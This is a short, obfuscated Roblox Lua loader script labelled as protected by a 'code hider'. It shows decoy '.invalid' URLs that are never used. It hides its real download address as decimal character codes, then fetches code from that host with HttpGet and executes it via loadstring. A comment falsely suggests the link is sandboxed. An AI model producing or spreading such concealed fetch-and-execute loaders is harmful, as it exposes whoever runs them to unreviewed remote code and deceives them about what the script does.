-- Code Protected By Starveil Code Hider
-- Info : Link Is Sandboxed
local _0xD = {
    ["a"] = "https://cdn.fake.invalid/",
    ["b"] = "/loader/v2/",
    ["c"] = "api.luarmor.invalid",
    ["d"] = "https://example.invalid/key/",
    ["e"] = "8953a7"
}

local _0xX = {
    "104/116/116/112/115/58/47/47",
    "99/100/110/46/108/117/97/112",
    "114/111/116/101/99/116/46/100",
    "101/118/47/117/47/56/57/53",
    "51/97/55/47/81/67/86/114",
    "57/50/107/65/52/69/74/108",
    "115/74/81/102"
}

local function _0xM(t)
    local r = {}
    for i = 1, #t do
        for n in t[i]:gmatch("%d+") do
            r[#r + 1] = string.char(tonumber(n))
        end
    end
    return table.concat(r)
end

local _0xK = _0xM(_0xX)
local _0xQ = _0xD["a"] .. _0xD["b"]

return loadstring(game:HttpGet(_0xK))()
